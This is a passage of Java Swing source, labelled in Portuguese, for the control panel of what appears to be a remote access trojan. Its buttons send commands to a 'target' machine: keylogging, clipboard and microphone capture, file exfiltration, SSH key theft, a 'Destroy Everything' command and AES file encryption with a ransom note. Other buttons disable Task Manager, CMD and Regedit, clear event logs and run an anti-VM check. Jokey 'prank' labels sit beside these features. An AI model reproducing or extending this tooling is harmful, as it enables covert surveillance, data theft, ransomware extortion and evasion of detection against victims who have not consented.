        footer.setBorder(new CompoundBorder(new MatteBorder(1, 0, 0, 0, BORDER_COLOR), new EmptyBorder(8, 0, 0, 0)));
        footer.add(createAccentButton("Qualidade JPG", NEON_YELLOW, e -> sendDirectCommand("quality")));
        footer.add(createAccentButton("FPS (" + ServerImageComponents.FPS + ")", NEON_CYAN, e -> {
            String val = JOptionPane.showInputDialog(getInstance(), "FPS:", "FPS", JOptionPane.PLAIN_MESSAGE);
            if (val != null && !val.isEmpty()) sendDirectCommand("fps " + val.trim());
        }));
        footer.add(createAccentButton("Controle Remoto", NEON, e -> sendDirectCommand("control")));
        panel.add(footer, BorderLayout.SOUTH);

        return panel;
    }

    private JPanel createMessagesTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(15, 15));
        panel.setBorder(new EmptyBorder(20, 20, 20, 20));

        JLabel headerLbl = new JLabel("Comunicação & Espionagem — Mensagens, clipboard, keylogger e controle de áudio");
        headerLbl.setFont(new Font("Consolas", Font.PLAIN, 12));
        headerLbl.setForeground(TEXT_MUTED);
        headerLbl.setBorder(new EmptyBorder(0, 0, 10, 0));
        panel.add(headerLbl, BorderLayout.NORTH);

        JPanel grid = new JPanel(new GridLayout(1, 3, 12, 12));
        grid.setOpaque(false);

        // --- Communication ---
        JPanel comCard = new JPanel(new BorderLayout(0, 8));
        comCard.setOpaque(false);
        comCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON.getRed(), NEON.getGreen(), NEON.getBlue(), 60), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel comTitle = new JLabel("[COMUNICAÇÃO]");
        comTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        comTitle.setForeground(NEON);
        JLabel comDesc = new JLabel("<html>Envie mensagens, popups e abra<br>chats em tempo real com o alvo.</html>");
        comDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        comDesc.setForeground(TEXT_MUTED);
        JPanel comHead = new JPanel(new BorderLayout(0, 4));
        comHead.setOpaque(false);
        comHead.add(comTitle, BorderLayout.NORTH);
        comHead.add(comDesc, BorderLayout.CENTER);
        comCard.add(comHead, BorderLayout.NORTH);

        JPanel comBtns = new JPanel(new GridLayout(0, 1, 5, 5));
        comBtns.setOpaque(false);
        comBtns.add(createAccentButton("Enviar Mensagem / Pergunta", NEON, e -> {
            String msg = JOptionPane.showInputDialog(getInstance(), "Mensagem:", "Mensagem", JOptionPane.PLAIN_MESSAGE);
            if (msg != null && !msg.isEmpty()) sendDirectCommand(msg.endsWith("?") ? "ask " + msg : "msg " + msg);
        }));
        comBtns.add(createAccentButton("Chat de Texto", NEON, e -> sendDirectCommand("chat <")));
        comBtns.add(createAccentButton("Digitar no Teclado", NEON_CYAN, e -> {
            String txt = JOptionPane.showInputDialog(getInstance(), "Texto para digitar:", "Type", JOptionPane.PLAIN_MESSAGE);
            if (txt != null && !txt.isEmpty()) sendDirectCommand("type " + txt);
        }));
        comCard.add(comBtns, BorderLayout.CENTER);

        // --- Espionage ---
        JPanel spyCard = new JPanel(new BorderLayout(0, 8));
        spyCard.setOpaque(false);
        spyCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_RED.getRed(), NEON_RED.getGreen(), NEON_RED.getBlue(), 60), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel spyTitle = new JLabel("[ESPIONAGEM]");
        spyTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        spyTitle.setForeground(NEON_RED);
        JLabel spyDesc = new JLabel("<html>Monitore teclado, clipboard e<br>capture tudo silenciosamente.</html>");
        spyDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        spyDesc.setForeground(TEXT_MUTED);
        JPanel spyHead = new JPanel(new BorderLayout(0, 4));
        spyHead.setOpaque(false);
        spyHead.add(spyTitle, BorderLayout.NORTH);
        spyHead.add(spyDesc, BorderLayout.CENTER);
        spyCard.add(spyHead, BorderLayout.NORTH);

        JPanel spyBtns = new JPanel(new GridLayout(0, 1, 5, 5));
        spyBtns.setOpaque(false);
        spyBtns.add(createAccentButton("Keylogger ON/OFF", NEON_RED, e -> sendDirectCommand("keylogger")));
        spyBtns.add(createAccentButton("Capturar Clipboard", NEON_RED, e -> sendDirectCommand("clipboard <<<")));
        spyBtns.add(createAccentButton("Definir Clipboard", NEON_YELLOW, e -> {
            String txt = JOptionPane.showInputDialog(getInstance(), "Texto para o clipboard:", "Clipboard", JOptionPane.PLAIN_MESSAGE);
            if (txt != null) sendDirectCommand("clipboard " + txt);
        }));
        spyCard.add(spyBtns, BorderLayout.CENTER);

        // --- Audio ---
        JPanel audioCard = new JPanel(new BorderLayout(0, 8));
        audioCard.setOpaque(false);
        audioCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_GREEN.getRed(), NEON_GREEN.getGreen(), NEON_GREEN.getBlue(), 60), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel audioTitle = new JLabel("[ÁUDIO]");
        audioTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        audioTitle.setForeground(NEON_GREEN);
        JLabel audioDesc = new JLabel("<html>Grave áudio do microfone, fale<br>pelo speaker com TTS e chat de voz.</html>");
        audioDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        audioDesc.setForeground(TEXT_MUTED);
        JPanel audioHead = new JPanel(new BorderLayout(0, 4));
        audioHead.setOpaque(false);
        audioHead.add(audioTitle, BorderLayout.NORTH);
        audioHead.add(audioDesc, BorderLayout.CENTER);
        audioCard.add(audioHead, BorderLayout.NORTH);

        JPanel audioBtns = new JPanel(new GridLayout(0, 1, 5, 5));
        audioBtns.setOpaque(false);
        audioBtns.add(createAccentButton("Chat de Voz", NEON_GREEN, e -> sendDirectCommand("audio controls")));
        audioBtns.add(createAccentButton("Gravar Microfone", NEON_GREEN, e -> {
            String secs = JOptionPane.showInputDialog(getInstance(), "Tempo em segundos:", "Gravar", JOptionPane.PLAIN_MESSAGE);
            if (secs != null && !secs.isEmpty()) sendDirectCommand("audio " + secs);
        }));
        audioBtns.add(createAccentButton("Text-to-Speech", NEON_CYAN, e -> {
            String txt = JOptionPane.showInputDialog(getInstance(), "Texto para sintetizar:", "TTS", JOptionPane.PLAIN_MESSAGE);
            if (txt != null && !txt.isEmpty()) sendDirectCommand("voice " + txt);
        }));
        audioCard.add(audioBtns, BorderLayout.CENTER);

        grid.add(wrapCardBg(comCard));
        grid.add(wrapCardBg(spyCard));
        grid.add(wrapCardBg(audioCard));
        panel.add(grid, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createFilesTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(0, 0));
        panel.setBorder(new EmptyBorder(15, 15, 15, 15));

        // ===== TOP TOOLBAR (Explorer-style) =====
        JPanel toolbar = new JPanel(new BorderLayout(8, 0));
        toolbar.setOpaque(false);
        toolbar.setBorder(new CompoundBorder(
                new MatteBorder(0, 0, 1, 0, BORDER_COLOR),
                new EmptyBorder(8, 8, 10, 8)));

        JPanel navButtons = new JPanel(new FlowLayout(FlowLayout.LEFT, 4, 0));
        navButtons.setOpaque(false);
        navButtons.add(createAccentButton("<", NEON_CYAN, e -> sendDirectCommand("cd ..")));
        navButtons.add(createAccentButton("user.dir", NEON_CYAN, e -> sendDirectCommand("cd user.dir")));
        navButtons.add(createAccentButton("user.home", NEON_CYAN, e -> sendDirectCommand("cd user.home")));
        navButtons.add(createAccentButton("Listar", NEON_GREEN, e -> sendDirectCommand("ls")));
        toolbar.add(navButtons, BorderLayout.WEST);

        JPanel pathPanel = new JPanel(new BorderLayout(6, 0));
        pathPanel.setOpaque(false);
        JLabel pathIcon = new JLabel(">");
        pathIcon.setFont(new Font("Consolas", Font.BOLD, 14));
        pathIcon.setForeground(NEON_CYAN);
        JTextField pathField = new JTextField();
        pathField.setFont(new Font("Consolas", Font.PLAIN, 13));
        pathField.setBackground(BG_DARK_2);
        pathField.setForeground(TEXT_MAIN);
        pathField.setCaretColor(NEON);
        pathField.setBorder(new CompoundBorder(
                new LineBorder(BORDER_COLOR, 1, true),
                new EmptyBorder(4, 8, 4, 8)));
        pathField.setToolTipText("Digite um caminho e pressione Enter para navegar");
        pathField.addActionListener(e -> {
            String path = pathField.getText().trim();
            if (!path.isEmpty()) sendDirectCommand("cd " + path);
        });
        pathPanel.add(pathIcon, BorderLayout.WEST);
        pathPanel.add(pathField, BorderLayout.CENTER);
        toolbar.add(pathPanel, BorderLayout.CENTER);

        JPanel searchPanel = new JPanel(new FlowLayout(FlowLayout.RIGHT, 4, 0));
        searchPanel.setOpaque(false);
        searchPanel.add(createAccentButton("Procurar", NEON_YELLOW, e -> {
            String q = JOptionPane.showInputDialog(getInstance(), "Parte do nome do arquivo:", "Buscar Arquivo", JOptionPane.PLAIN_MESSAGE);
            if (q != null && !q.isEmpty()) sendDirectCommand("findfile " + q);
        }));
        toolbar.add(searchPanel, BorderLayout.EAST);

        panel.add(toolbar, BorderLayout.NORTH);

        // ===== MAIN CONTENT =====
        JPanel mainContent = new JPanel(new BorderLayout(10, 0));
        mainContent.setOpaque(false);
        mainContent.setBorder(new EmptyBorder(10, 0, 0, 0));

        // --- LEFT SIDEBAR: Quick Access ---
        JPanel sidebar = new JPanel(new BorderLayout(0, 8));
        sidebar.setOpaque(false);
        sidebar.setPreferredSize(new Dimension(190, 0));
        sidebar.setBorder(new CompoundBorder(
                new MatteBorder(0, 0, 0, 1, BORDER_COLOR),
                new EmptyBorder(0, 0, 0, 10)));

        JLabel sideTitle = new JLabel("Acesso Rápido");
        sideTitle.setFont(new Font("Consolas", Font.BOLD, 13));
        sideTitle.setForeground(NEON);
        sideTitle.setBorder(new EmptyBorder(0, 2, 6, 0));
        sidebar.add(sideTitle, BorderLayout.NORTH);

        JPanel quickLocations = new JPanel(new GridLayout(0, 1, 3, 3));
        quickLocations.setOpaque(false);
        String[][] locations = {
                {"Desktop", "cd Desktop"}, {"Documents", "cd Documents"},
                {"Downloads", "cd Downloads"}, {"AppData", "cd AppData"},
                {"Temp", "cd %TEMP%"}, {"Raiz C:\\", "cd C:\\"},
                {"Program Files", "cd C:\\Program Files"},
                {"Windows", "cd C:\\Windows"},
                {"Pasta .ssh", "cd .ssh"}
        };
        for (String[] loc : locations) {
            JButton locBtn = new JButton(loc[0]);
            locBtn.setFont(new Font("Consolas", Font.PLAIN, 11));
            locBtn.setForeground(TEXT_MUTED);
            locBtn.setContentAreaFilled(false);
            locBtn.setFocusPainted(false);
            locBtn.setBorder(new EmptyBorder(5, 8, 5, 8));
            locBtn.setHorizontalAlignment(SwingConstants.LEFT);
            locBtn.setCursor(Cursor.getPredefinedCursor(Cursor.HAND_CURSOR));
            final String cmd = loc[1];
            locBtn.addActionListener(e -> sendDirectCommand(cmd));
            locBtn.addMouseListener(new MouseAdapter() {
                @Override
                public void mouseEntered(MouseEvent e) {
                    locBtn.setForeground(NEON_CYAN);
                }

                @Override
                public void mouseExited(MouseEvent e) {
                    locBtn.setForeground(TEXT_MUTED);
                }
            });
            quickLocations.add(locBtn);
        }
        JScrollPane sideScroll = new JScrollPane(quickLocations);
        sideScroll.setOpaque(false);
        sideScroll.getViewport().setOpaque(false);
        sideScroll.setBorder(null);
        sidebar.add(sideScroll, BorderLayout.CENTER);

        mainContent.add(sidebar, BorderLayout.WEST);

        // --- CENTER: Operation panels ---
        JPanel centerGrid = new JPanel(new GridLayout(2, 2, 10, 10));
        centerGrid.setOpaque(false);

        // Transfer card
        JPanel transCard = new JPanel(new BorderLayout(0, 6));
        transCard.setOpaque(false);
        transCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_GREEN.getRed(), NEON_GREEN.getGreen(), NEON_GREEN.getBlue(), 60), 1, true),
                new EmptyBorder(10, 10, 10, 10)));
        JLabel transTitle = new JLabel("Transferência");
        transTitle.setFont(new Font("Consolas", Font.BOLD, 13));
        transTitle.setForeground(NEON_GREEN);
        transCard.add(transTitle, BorderLayout.NORTH);
        JPanel transBtns = new JPanel(new GridLayout(0, 1, 3, 3));
        transBtns.setOpaque(false);
        transBtns.add(createAccentButton("Receber do Alvo", NEON_GREEN, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo/Pasta:", "Receive", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("receive " + f);
        }));
        transBtns.add(createAccentButton("Enviar ao Alvo", NEON_GREEN, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo/Pasta:", "Send", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("send " + f);
        }));
        transBtns.add(createAccentButton("Download URL", NEON_PURPLE, e -> {
            String u = JOptionPane.showInputDialog(getInstance(), "URL:", "Download", JOptionPane.PLAIN_MESSAGE);
            if (u != null && !u.isEmpty()) sendDirectCommand("download " + u);
        }));
        transCard.add(transBtns, BorderLayout.CENTER);

        // File operations card
        JPanel opsCard = new JPanel(new BorderLayout(0, 6));
        opsCard.setOpaque(false);
        opsCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_YELLOW.getRed(), NEON_YELLOW.getGreen(), NEON_YELLOW.getBlue(), 60), 1, true),
                new EmptyBorder(10, 10, 10, 10)));
        JLabel opsTitle = new JLabel("Operações");
        opsTitle.setFont(new Font("Consolas", Font.BOLD, 13));
        opsTitle.setForeground(NEON_YELLOW);
        opsCard.add(opsTitle, BorderLayout.NORTH);
        JPanel opsBtns = new JPanel(new GridLayout(0, 2, 3, 3));
        opsBtns.setOpaque(false);
        opsBtns.add(createAccentButton("Copiar", NEON_YELLOW, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Origem-/-Destino:", "Copy", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("copy " + f);
        }));
        opsBtns.add(createAccentButton("Mover", NEON_YELLOW, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Origem-/-Destino:", "Move", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("move " + f);
        }));
        opsBtns.add(createAccentButton("Excluir", NEON_RED, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo/Pasta:", "Delete", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("del " + f);
        }));
        opsBtns.add(createAccentButton("Criar Pasta", NEON_CYAN, e -> {
            String d = JOptionPane.showInputDialog(getInstance(), "Nome:", "MkDir", JOptionPane.PLAIN_MESSAGE);
            if (d != null && !d.isEmpty()) sendDirectCommand("mkdir " + d);
        }));
        opsCard.add(opsBtns, BorderLayout.CENTER);

        // View & Compress card
        JPanel viewCard = new JPanel(new BorderLayout(0, 6));
        viewCard.setOpaque(false);
        viewCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_PURPLE.getRed(), NEON_PURPLE.getGreen(), NEON_PURPLE.getBlue(), 60), 1, true),
                new EmptyBorder(10, 10, 10, 10)));
        JLabel viewTitle = new JLabel("Visualizar & Comprimir");
        viewTitle.setFont(new Font("Consolas", Font.BOLD, 13));
        viewTitle.setForeground(NEON_PURPLE);
        viewCard.add(viewTitle, BorderLayout.NORTH);
        JPanel viewBtns = new JPanel(new GridLayout(0, 1, 3, 3));
        viewBtns.setOpaque(false);
        viewBtns.add(createAccentButton("Visualizar Arquivo", NEON_PURPLE, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo:", "View", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("view " + f);
        }));
        viewBtns.add(createAccentButton("Detalhes", NEON_PURPLE, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo:", "FileInfo", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("fileinfo " + f);
        }));
        viewBtns.add(createAccentButton("Zipar", NEON_PURPLE, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Pasta/Arquivo:", "Zip", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("zip " + f);
        }));
        viewBtns.add(createAccentButton("Deszipar", NEON_PURPLE, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo .zip:", "Unzip", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("unzip " + f);
        }));
        viewCard.add(viewBtns, BorderLayout.CENTER);

        // Security card
        JPanel secCard = new JPanel(new BorderLayout(0, 6));
        secCard.setOpaque(false);
        secCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_RED.getRed(), NEON_RED.getGreen(), NEON_RED.getBlue(), 60), 1, true),
                new EmptyBorder(10, 10, 10, 10)));
        JLabel secTitle = new JLabel("Segurança & Dados");
        secTitle.setFont(new Font("Consolas", Font.BOLD, 13));
        secTitle.setForeground(NEON_RED);
        secCard.add(secTitle, BorderLayout.NORTH);
        JPanel secBtns = new JPanel(new GridLayout(0, 1, 3, 3));
        secBtns.setOpaque(false);
        secBtns.add(createAccentButton("Chaves SSH", NEON_RED, e -> {
            String k = JOptionPane.showInputDialog(getInstance(), "getkey/list:", "SSH Key", JOptionPane.PLAIN_MESSAGE);
            if (k != null && !k.isEmpty()) sendDirectCommand("sshkey " + k);
        }));
        secBtns.add(createAccentButton("Hash Arquivo", NEON_RED, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Caminho do arquivo:", "Hash", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("hash " + f);
        }));
        secBtns.add(createAccentButton("Abrir Arquivo", NEON, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo/Pasta:", "Open", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("open " + f);
        }));
        secBtns.add(createAccentButton("Destroy Everything", new Color(255, 50, 50), e -> sendDirectCommand("destroyeverything")));
        secCard.add(secBtns, BorderLayout.CENTER);

        centerGrid.add(wrapCardBg(transCard));
        centerGrid.add(wrapCardBg(opsCard));
        centerGrid.add(wrapCardBg(viewCard));
        centerGrid.add(wrapCardBg(secCard));

        mainContent.add(centerGrid, BorderLayout.CENTER);
        panel.add(mainContent, BorderLayout.CENTER);

        return panel;
    }

    private JPanel createFunctionsTab() {
        JPanel panel = new GradientPanel(BG_DARK_1, BG_DARK_2);
        panel.setLayout(new BorderLayout(15, 15));
        panel.setBorder(new EmptyBorder(20, 20, 20, 20));

        JLabel headerLbl = new JLabel("Funções & Pranks — Controle do sistema, sustos, travessuras e diversão");
        headerLbl.setFont(new Font("Consolas", Font.PLAIN, 12));
        headerLbl.setForeground(TEXT_MUTED);
        headerLbl.setBorder(new EmptyBorder(0, 0, 10, 0));
        panel.add(headerLbl, BorderLayout.NORTH);

        JPanel mainGrid = new JPanel(new GridLayout(0, 2, 12, 12));
        mainGrid.setOpaque(false);

        // ===== SCARES & PRANKS =====
        JPanel scareCard = new JPanel(new BorderLayout(0, 8));
        scareCard.setOpaque(false);
        scareCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_RED.getRed(), NEON_RED.getGreen(), NEON_RED.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel scareTitle = new JLabel("[SUSTOS & PRANKS]");
        scareTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        scareTitle.setForeground(NEON_RED);
        JLabel scareDesc = new JLabel("<html>Efeitos visuais, sustos e travessuras inspirados<br>em vírus clássicos. Diversão garantida!</html>");
        scareDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        scareDesc.setForeground(TEXT_MUTED);
        JPanel scareHead = new JPanel(new BorderLayout(0, 4));
        scareHead.setOpaque(false);
        scareHead.add(scareTitle, BorderLayout.NORTH);
        scareHead.add(scareDesc, BorderLayout.CENTER);
        scareCard.add(scareHead, BorderLayout.NORTH);

        JPanel scareBtns = new JPanel(new GridLayout(0, 2, 5, 5));
        scareBtns.setOpaque(false);
        scareBtns.add(createAccentButton("BSOD Falsa", NEON_RED, e -> sendDirectCommand("jumpscare bsod")));
        scareBtns.add(createAccentButton("Caveira", NEON_RED, e -> sendDirectCommand("jumpscare skull")));
        scareBtns.add(createAccentButton("Tela Derretendo", NEON_RED, e -> sendDirectCommand("jumpscare melt")));
        scareBtns.add(createAccentButton("Glitch", NEON_RED, e -> sendDirectCommand("jumpscare glitch")));
        scareBtns.add(createAccentButton("Olhos", NEON_RED, e -> sendDirectCommand("jumpscare eyes")));
        scareBtns.add(createAccentButton("Mensagens", NEON_RED, e -> sendDirectCommand("jumpscare message")));
        scareBtns.add(createAccentButton("Matrix", NEON_GREEN, e -> sendDirectCommand("jumpscare matrix")));
        scareBtns.add(createAccentButton("Tela Rachada", NEON_RED, e -> sendDirectCommand("jumpscare crack")));
        scareBtns.add(createAccentButton("Flash Vermelho", NEON_RED, e -> sendDirectCommand("jumpscare red")));
        scareBtns.add(createAccentButton("TUDO!", new Color(255, 50, 50), e -> sendDirectCommand("jumpscare all")));
        scareBtns.add(createAccentButton("Parar Sustos", NEON_YELLOW, e -> sendDirectCommand("jumpscare stop")));
        scareBtns.add(createAccentButton("Pato Ladrão!", NEON_YELLOW, e -> sendDirectCommand("duckhunt start")));
        scareCard.add(scareBtns, BorderLayout.CENTER);

        // ===== SCREEN PRANKS =====
        JPanel prankCard = new JPanel(new BorderLayout(0, 8));
        prankCard.setOpaque(false);
        prankCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON_PURPLE.getRed(), NEON_PURPLE.getGreen(), NEON_PURPLE.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel prankTitle = new JLabel("[TELA & CRIPTOGRAFIA]");
        prankTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        prankTitle.setForeground(NEON_PURPLE);
        JLabel prankDesc = new JLabel("<html>Pranks de tela, efeitos visuais e sistema<br>de criptografia AES-256 (ransomware demo).</html>");
        prankDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        prankDesc.setForeground(TEXT_MUTED);
        JPanel prankHead = new JPanel(new BorderLayout(0, 4));
        prankHead.setOpaque(false);
        prankHead.add(prankTitle, BorderLayout.NORTH);
        prankHead.add(prankDesc, BorderLayout.CENTER);
        prankCard.add(prankHead, BorderLayout.NORTH);

        JPanel prankBtns = new JPanel(new GridLayout(0, 2, 5, 5));
        prankBtns.setOpaque(false);
        prankBtns.add(createAccentButton("Tela Invertida", NEON_PURPLE, e -> sendDirectCommand("prank flip")));
        prankBtns.add(createAccentButton("Tela Tremendo", NEON_PURPLE, e -> sendDirectCommand("prank shake")));
        prankBtns.add(createAccentButton("Congelar Tela", NEON_PURPLE, e -> sendDirectCommand("prank freeze")));
        prankBtns.add(createAccentButton("Pixelizar", NEON_PURPLE, e -> sendDirectCommand("prank pixel")));
        prankBtns.add(createAccentButton("Arco-Íris", NEON_PURPLE, e -> sendDirectCommand("prank rainbow")));
        prankBtns.add(createAccentButton("Rastro de Cursor", NEON_PURPLE, e -> sendDirectCommand("prank cursor")));
        prankBtns.add(createAccentButton("Chuva de Código", NEON_GREEN, e -> sendDirectCommand("prank rain")));
        prankBtns.add(createAccentButton("Parar Pranks", NEON_YELLOW, e -> sendDirectCommand("prank stop")));
        prankBtns.add(createAccentButton("Encriptar Arquivo", NEON_RED, e -> {
            String[] options = {"Arquivo", "Pasta inteira"};
            int choice = JOptionPane.showOptionDialog(getInstance(), "O que deseja criptografar?", "Encriptar",
                    JOptionPane.DEFAULT_OPTION, JOptionPane.QUESTION_MESSAGE, null, options, options[0]);
            if (choice < 0) return;
            String pathLabel = choice == 0 ? "Caminho do arquivo:" : "Caminho da pasta:";
            String path = JOptionPane.showInputDialog(getInstance(), pathLabel, "Encriptar - Caminho", JOptionPane.PLAIN_MESSAGE);
            if (path == null || path.trim().isEmpty()) return;
            String pass = JOptionPane.showInputDialog(getInstance(), "Senha de criptografia:", "Encriptar - Senha", JOptionPane.PLAIN_MESSAGE);
            if (pass == null || pass.trim().isEmpty()) return;
            String cmd = choice == 0 ? "encrypt " + path.trim() + " " + pass.trim() : "encrypt folder " + path.trim() + " " + pass.trim();
            sendDirectCommand(cmd);
        }));
        prankBtns.add(createAccentButton("Decriptar Arquivo", NEON_GREEN, e -> {
            String[] options = {"Arquivo", "Pasta inteira"};
            int choice = JOptionPane.showOptionDialog(getInstance(), "O que deseja descriptografar?", "Decriptar",
                    JOptionPane.DEFAULT_OPTION, JOptionPane.QUESTION_MESSAGE, null, options, options[0]);
            if (choice < 0) return;
            String pathLabel = choice == 0 ? "Caminho do arquivo .locked:" : "Caminho da pasta:";
            String path = JOptionPane.showInputDialog(getInstance(), pathLabel, "Decriptar - Caminho", JOptionPane.PLAIN_MESSAGE);
            if (path == null || path.trim().isEmpty()) return;
            String pass = JOptionPane.showInputDialog(getInstance(), "Senha de descriptografia:", "Decriptar - Senha", JOptionPane.PLAIN_MESSAGE);
            if (pass == null || pass.trim().isEmpty()) return;
            String cmd = choice == 0 ? "decrypt " + path.trim() + " " + pass.trim() : "decrypt folder " + path.trim() + " " + pass.trim();
            sendDirectCommand(cmd);
        }));
        prankBtns.add(createAccentButton("Nota de Resgate", NEON_RED, e -> sendDirectCommand("encrypt ransom")));
        prankBtns.add(createAccentButton("Restaurar Pato", NEON_GREEN, e -> sendDirectCommand("duckhunt restore")));
        prankCard.add(prankBtns, BorderLayout.CENTER);

        // ===== SYSTEM CONTROL =====
        JPanel sysCard = new JPanel(new BorderLayout(0, 8));
        sysCard.setOpaque(false);
        sysCard.setBorder(new CompoundBorder(
                new LineBorder(new Color(NEON.getRed(), NEON.getGreen(), NEON.getBlue(), 80), 1, true),
                new EmptyBorder(14, 14, 14, 14)));
        JLabel sysTitle = new JLabel("[CONTROLE DO SISTEMA]");
        sysTitle.setFont(new Font("Consolas", Font.BOLD, 15));
        sysTitle.setForeground(NEON);
        JLabel sysDesc = new JLabel("<html>Controle o sistema operacional do alvo:<br>desligar, reiniciar, explorer e mais.</html>");
        sysDesc.setFont(new Font("Consolas", Font.PLAIN, 11));
        sysDesc.setForeground(TEXT_MUTED);
        JPanel sysHead = new JPanel(new BorderLayout(0, 4));
        sysHead.setOpaque(false);
        sysHead.add(sysTitle, BorderLayout.NORTH);
        sysHead.add(sysDesc, BorderLayout.CENTER);
        sysCard.add(sysHead, BorderLayout.NORTH);

        JPanel sysBtns = new JPanel(new GridLayout(0, 2, 5, 5));
        sysBtns.setOpaque(false);
        sysBtns.add(createAccentButton("Desligar PC", NEON_RED, e -> sendDirectCommand("functions shutdown")));
        sysBtns.add(createAccentButton("Reiniciar PC", NEON_YELLOW, e -> sendDirectCommand("functions restart")));
        sysBtns.add(createAccentButton("Logoff", NEON_YELLOW, e -> sendDirectCommand("functions logoff")));
        sysBtns.add(createAccentButton("Área de Trabalho", NEON, e -> sendDirectCommand("functions desktop")));
        sysBtns.add(createAccentButton("Abrir Explorer", NEON, e -> sendDirectCommand("functions explorer")));
        sysBtns.add(createAccentButton("Matar Explorer", NEON_RED, e -> sendDirectCommand("functions killexplorer")));
        sysBtns.add(createAccentButton("Liberar Memória", NEON_CYAN, e -> sendDirectCommand("gc")));
        sysBtns.add(createAccentButton("Funções Avançadas", NEON, e -> sendDirectCommand("functionspanel")));
        sysBtns.add(createAccentButton("Wallpaper", NEON_PURPLE, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo:", "Wallpaper", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("wallpaper " + f);
        }));
        sysBtns.add(createAccentButton("Abrir Arquivo", NEON, e -> {
            String f = JOptionPane.showInputDialog(getInstance(), "Arquivo/Pasta:", "Open", JOptionPane.PLAIN_MESSAGE);
            if (f != null && !f.isEmpty()) sendDirectCommand("open " + f);
        }));
        sysBtns.add(createAccentButton("Travar PC", NEON_RED, e -> sendDirectCommand("functions lock")));
        sysBtns.add(createAccentButton("Monitor OFF", NEON_YELLOW, e -> sendDirectCommand("functions monitoroff")));
        sysBtns.add(createAccentButton("TaskMgr OFF", NEON_RED, e -> sendDirectCommand("functions taskmgr")));
        sysBtns.add(createAccentButton("TaskMgr ON", NEON_GREEN, e -> sendDirectCommand("functions taskmgron")));
        sysBtns.add(createAccentButton("CMD OFF", NEON_RED, e -> sendDirectCommand("functions cmddisable")));
        sysBtns.add(createAccentButton("CMD ON", NEON_GREEN, e -> sendDirectCommand("functions cmdenable")));
        sysBtns.add(createAccentButton("Regedit OFF", NEON_RED, e -> sendDirectCommand("functions disableregistry")));
        sysBtns.add(createAccentButton("Regedit ON", NEON_GREEN, e -> sendDirectCommand("functions enableregistry")));
        sysBtns.add(createAccentButton("Esconder Taskbar", NEON_PURPLE, e -> sendDirectCommand("functions taskbar")));
        sysBtns.add(createAccentButton("Mostrar Taskbar", NEON, e -> sendDirectCommand("functions taskbaron")));
        sysBtns.add(createAccentButton("Esconder Ícones", NEON_PURPLE, e -> sendDirectCommand("functions hidedesktop")));
        sysBtns.add(createAccentButton("Mostrar Ícones", NEON, e -> sendDirectCommand("functions showdesktop")));
        sysBtns.add(createAccentButton("Mouse Invertido", NEON_YELLOW, e -> sendDirectCommand("functions reversemouse")));
        sysBtns.add(createAccentButton("Mouse Normal", NEON, e -> sendDirectCommand("functions normalmouse")));
        sysBtns.add(createAccentButton("Limpar Event Log", NEON_RED, e -> sendDirectCommand("functions clearevents")));
        sysBtns.add(createAccentButton("Limpar Temp", NEON_CYAN, e -> sendDirectCommand("functions cleantemp")));
        sysBtns.add(createAccentButton("Anti-VM Check", NEON_CYAN, e -> sendDirectCommand("functions antivm")));
